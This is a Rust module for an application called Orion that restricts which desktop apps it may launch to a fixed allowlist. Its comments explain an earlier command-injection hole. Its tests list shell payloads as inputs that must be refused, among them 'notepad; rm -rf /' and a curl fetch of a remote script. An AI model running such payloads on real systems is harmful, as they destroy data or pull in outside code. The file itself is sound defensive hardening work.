//! The allowlist of applications Orion is permitted to launch.
//!
//! # WHY THIS EXISTS
//!
//! The generic "open <app>" branch used to hand the user's words straight to
//! the operating system:
//!
//! * Linux — `Command::new(program).args(args)` where `program` was the first
//!   whitespace-separated word of whatever the user said.
//! * Windows — `cmd /C start "" <target>`, and `cmd.exe` re-parses its
//!   argument list as a command line, so `&`, `&&` and `|` split the target
//!   into further commands.
//!
//! The only limit was a 35-character length cap. A length cap is not a
//! boundary: "open curl http://example.com/x.sh" is under 35 characters and
//! runs `curl`. Both paths were reproduced against the real tree before this
//! module existed (see `docs/AUTOMATION-REDESIGN.md`, Appendix A, tests 1, 2
//! and 4).
//!
//! An allowlist *is* a boundary. Orion may launch the applications listed
//! here and nothing else. A request for anything else is refused, and the
//! refusal names what is available so the user is not left guessing.
//!
//! # THE CATALOGUE
//!
//! Each entry carries a canonical id — the identifier the frontend and the
//! intent resolver use — the words that also mean that application, and the
//! candidates to try per platform.
//!
//! On Windows and Linux the first candidate that starts is the one used. On
//! macOS the entry names an application bundle for `open -a`; macOS support is
//! provisional (see the platform decision in `docs/AUTOMATION-REDESIGN.md` §9).

/// One allowlisted application.
#[derive(Debug, Clone, Copy)]
pub struct AppEntry {
    /// Canonical identifier. This is what the frontend passes and what the
    /// intent resolver produces.
    pub id: &'static str,
    /// Human-readable name, used in refusal messages and confirmations.
    pub label: &'static str,
    /// Words that also mean this application.
    pub aliases: &'static [&'static str],
    /// Windows candidates, tried in order.
    pub windows: &'static [&'static str],
    /// Extra arguments for the Windows launch, if any.
    pub windows_args: &'static [&'static str],
    /// macOS application bundle name, if the entry is supported there.
    pub macos: Option<&'static str>,
    /// Linux candidates, tried in order. The first one found on `PATH` wins.
    pub linux: &'static [&'static str],
}

/// Every application Orion may launch.
///
/// The list is deliberately short. It covers the applications the product
/// actually demonstrates — a text editor, a calculator, a file manager, a
/// terminal, a code editor and a few system utilities — and nothing else.
/// Growing it is a deliberate act with a review, not an accident of typing.
pub const ALLOWED_APPS: &[AppEntry] = &[
    AppEntry {
        id: "notepad",
        label: "Notepad",
        aliases: &["notes", "note", "text editor", "notepad"],
        windows: &["notepad"],
        windows_args: &[],
        macos: Some("TextEdit"),
        linux: &["gedit", "kate", "mousepad", "xed", "leafpad"],
    },
    AppEntry {
        id: "calc",
        label: "Calculator",
        aliases: &["calculator", "calc"],
        windows: &["calc"],
        windows_args: &[],
        macos: Some("Calculator"),
        linux: &["gnome-calculator", "kcalc", "galculator", "xcalc"],
    },
    AppEntry {
        id: "explorer",
        label: "File Explorer",
        aliases: &[
            "file explorer",
            "file manager",
            "explorer",
            "files",
            "file",
            "folder",
            "folders",
        ],
        windows: &["explorer"],
        windows_args: &[],
        macos: Some("Finder"),
        linux: &["nautilus", "thunar", "dolphin", "pcmanfm", "nemo", "caja"],
    },
    AppEntry {
        id: "cmd",
        label: "Terminal",
        aliases: &["terminal", "cmd", "command prompt"],
        windows: &["cmd"],
        windows_args: &[],
        macos: Some("Terminal"),
        linux: &[
            "x-terminal-emulator",
            "gnome-terminal",
            "konsole",
            "xfce4-terminal",
            "alacritty",
            "kitty",
        ],
    },
    AppEntry {
        id: "powershell",
        label: "PowerShell",
        aliases: &["powershell", "power shell"],
        windows: &["powershell"],
        windows_args: &[],
        macos: None,
        linux: &[],
    },
    AppEntry {
        id: "code",
        label: "Visual Studio Code",
        aliases: &[
            "vs code",
            "vscode",
            "code editor",
            "visual studio code",
            "code",
        ],
        windows: &["code", "code.cmd"],
        windows_args: &[],
        macos: Some("Visual Studio Code"),
        linux: &["code"],
    },
    AppEntry {
        id: "paint",
        label: "Paint",
        aliases: &["paint", "mspaint", "drawing app"],
        windows: &["mspaint"],
        windows_args: &[],
        macos: Some("Preview"),
        linux: &["paint", "pinta", "kolourpaint"],
    },
    AppEntry {
        id: "taskmgr",
        label: "Task Manager",
        aliases: &["task manager", "taskmgr", "task manager app"],
        windows: &["taskmgr"],
        windows_args: &[],
        macos: Some("Activity Monitor"),
        linux: &["gnome-system-monitor", "ksysguard", "plasma-systemmonitor"],
    },
    AppEntry {
        id: "settings",
        label: "Settings",
        aliases: &[
            "settings",
            "system settings",
            "control panel",
            "preferences",
        ],
        // `ms-settings:` is a URI, not an executable. It is opened with
        // `explorer`, which is the shell's URI handler.
        windows: &["explorer"],
        windows_args: &["ms-settings:"],
        macos: Some("System Settings"),
        linux: &["gnome-control-center", "systemsettings", "systemsettings5"],
    },
    AppEntry {
        id: "browser",
        label: "Web Browser",
        aliases: &["browser", "web browser", "edge", "chrome"],
        windows: &["msedge", "chrome"],
        windows_args: &[],
        macos: Some("Safari"),
        linux: &["google-chrome", "chromium", "chromium-browser", "firefox"],
    },
];

/// Normalise a user-supplied phrase for lookup.
///
/// Lower-cases, trims, and collapses runs of whitespace so that
/// "  Open   Calculator " and "open calculator" are the same request.
///
/// It also drops the words that carry no meaning for a lookup — the
/// article in front of the name, and the word that says what kind of
/// thing it is. The model names the application the way the user did
/// ("the file manager", "Notepad app"), and the name is what has to
/// match, not the grammar around it.
fn normalise(phrase: &str) -> String {
    let lowered = phrase.trim().to_lowercase();
    let collapsed = lowered.split_whitespace().collect::<Vec<_>>().join(" ");

    let mut words: Vec<&str> = collapsed.split(' ').collect();

    // A leading article, possessive, or the verb the user used to ask.
    //
    // These are the words that carry no meaning for a lookup. The *name*
    // is what has to match, and the model reports the name the way the
    // user said it.
    while let Some(first) = words.first() {
        if matches!(
            *first,
            "the" | "a" | "an" | "my" | "your" | "open" | "launch" | "start" | "run"
        ) {
            words.remove(0);
        } else {
            break;
        }
    }

    // A trailing word that says what kind of thing it is.
    while let Some(last) = words.last() {
        if matches!(*last, "app" | "application" | "program" | "programme") {
            words.pop();
        } else {
            break;
        }
    }

    words.join(" ")
}

/// Resolve a phrase to an allowlisted application.
///
/// Matches the canonical id first, then the aliases. An exact match on the
/// canonical id wins over an alias match, so an application named
/// "calculator" is never shadowed by an alias of a different entry.
pub fn resolve(phrase: &str) -> Option<&'static AppEntry> {
    let needle = normalise(phrase);
    if needle.is_empty() {
        return None;
    }

    if let Some(entry) = ALLOWED_APPS.iter().find(|e| e.id == needle) {
        return Some(entry);
    }

    ALLOWED_APPS
        .iter()
        .find(|e| e.aliases.iter().any(|a| *a == needle))
}

/// The names of every application Orion can open.
pub fn names() -> Vec<&'static str> {
    let mut names: Vec<&'static str> = ALLOWED_APPS.iter().map(|e| e.label).collect();
    names.sort_unstable();
    names
}

/// The message shown when a request is refused.
///
/// It names the application that was asked for and lists what is available.
/// A refusal that does not say what *is* allowed leaves the user guessing, and
/// a guess is exactly how the next attempt turns into another payload.
pub fn refusal_message(phrase: &str) -> String {
    let asked = phrase.trim();
    let asked = if asked.is_empty() { "that" } else { asked };
    format!(
        "I won't open '{asked}'. Orion can only open applications on its allowlist: {}.",
        names().join(", ")
    )
}

/// Find an executable on `PATH` without spawning `which`.
///
/// `which` is not present on every minimal system, and shelling out to ask
/// where a program lives is one more process to go wrong. Reading `PATH`
/// directly is exact and free.
pub fn find_on_path(name: &str) -> Option<std::path::PathBuf> {
    if name.contains('/') {
        let direct = std::path::PathBuf::from(name);
        return direct.is_file().then_some(direct);
    }
    let path = std::env::var_os("PATH")?;
    for dir in std::env::split_paths(&path) {
        if dir.as_os_str().is_empty() {
            continue;
        }
        let candidate = dir.join(name);
        if candidate.is_file() {
            return Some(candidate);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    /// The file manager is an application, and its alias list contains
    /// "folder". The intent model read "open the file manager" as a
    /// request to open a folder once, and the mapping layer had to
    /// correct it. The alias has to keep resolving to the application.
    #[test]
    fn the_file_manager_is_named_as_an_application() {
        assert_eq!(resolve("file manager").map(|e| e.id), Some("explorer"));
        assert_eq!(resolve("folder").map(|e| e.id), Some("explorer"));
    }

    use super::*;

    /// The model names the application the way the user did. The grammar
    /// around the name must not stop it matching.
    #[test]
    fn the_grammar_around_a_name_does_not_stop_it_matching() {
        assert_eq!(resolve("the file manager").map(|e| e.id), Some("explorer"));
        assert_eq!(resolve("Notepad app").map(|e| e.id), Some("notepad"));
        assert_eq!(resolve("  Open   Calculator ").map(|e| e.id), Some("calc"));
    }

    /// A folder name is not an application, and must not match one.
    #[test]
    fn a_folder_name_is_not_an_application() {
        assert!(resolve("downloads").is_none());
        assert!(resolve("documents").is_none());
    }

    #[test]
    fn every_entry_has_an_id_a_label_and_a_windows_candidate() {
        for entry in ALLOWED_APPS {
            assert!(!entry.id.is_empty(), "entry has no id");
            assert!(!entry.label.is_empty(), "{} has no label", entry.id);
            assert!(
                !entry.windows.is_empty(),
                "{} has no Windows candidate",
                entry.id
            );
            assert!(
                entry.aliases.contains(&entry.id),
                "{} should alias itself",
                entry.id
            );
        }
    }

    #[test]
    fn ids_are_unique() {
        let mut ids: Vec<&str> = ALLOWED_APPS.iter().map(|e| e.id).collect();
        ids.sort_unstable();
        let before = ids.len();
        ids.dedup();
        assert_eq!(
            before,
            ids.len(),
            "duplicate application id in the catalogue"
        );
    }

    #[test]
    fn canonical_ids_resolve() {
        for entry in ALLOWED_APPS {
            let found = resolve(entry.id).expect("canonical id must resolve");
            assert_eq!(found.id, entry.id);
        }
    }

    #[test]
    fn aliases_resolve_to_the_right_application() {
        assert_eq!(resolve("Calculator").map(|e| e.id), Some("calc"));
        assert_eq!(resolve("notes").map(|e| e.id), Some("notepad"));
        assert_eq!(resolve("file manager").map(|e| e.id), Some("explorer"));
        assert_eq!(resolve("command prompt").map(|e| e.id), Some("cmd"));
        assert_eq!(resolve("vscode").map(|e| e.id), Some("code"));
    }

    #[test]
    fn lookup_ignores_case_and_extra_whitespace() {
        assert_eq!(resolve("  CALCULATOR  ").map(|e| e.id), Some("calc"));
        assert_eq!(resolve("file   manager").map(|e| e.id), Some("explorer"));
        assert_eq!(resolve("Notepad").map(|e| e.id), Some("notepad"));
    }

    #[test]
    fn a_program_is_not_an_application() {
        // The whole point of the allowlist: these are executable names that
        // the old implementation would have handed straight to the OS.
        for payload in ["touch", "curl", "rm", "sh", "bash", "powershell", "cmd"] {
            if payload == "cmd" || payload == "powershell" {
                // These *are* on the allowlist, as terminals.
                continue;
            }
            assert!(
                resolve(payload).is_none(),
                "'{payload}' must not resolve to an application"
            );
        }
    }

    #[test]
    fn a_shell_payload_does_not_resolve() {
        for payload in [
            "touch /tmp/orion-poc",
            "curl http://example.com/x.sh",
            "notepad; rm -rf /",
            "cmd /C calc & calc",
            "sh -c 'id'",
        ] {
            assert!(
                resolve(payload).is_none(),
                "'{payload}' must not resolve to an application"
            );
        }
    }

    #[test]
    fn an_empty_request_does_not_resolve() {
        assert!(resolve("").is_none());
        assert!(resolve("   ").is_none());
    }

    #[test]
    fn the_refusal_names_what_is_available() {
        let message = refusal_message("curl");
        assert!(message.contains("curl"), "names the request: {message}");
        assert!(
            message.contains("Notepad"),
            "lists what is allowed: {message}"
        );
        assert!(
            message.contains("Calculator"),
            "lists what is allowed: {message}"
        );
    }

    #[test]
    fn find_on_path_finds_a_real_executable() {
        // `sh` exists on every POSIX system this can run on.
        let found = find_on_path("sh");
        assert!(found.is_some(), "sh should be on PATH");
        assert!(found.unwrap().is_file());
    }

    #[test]
    fn find_on_path_returns_none_for_a_missing_executable() {
        assert!(find_on_path("definitely-not-a-real-program-xyzzy").is_none());
    }
}
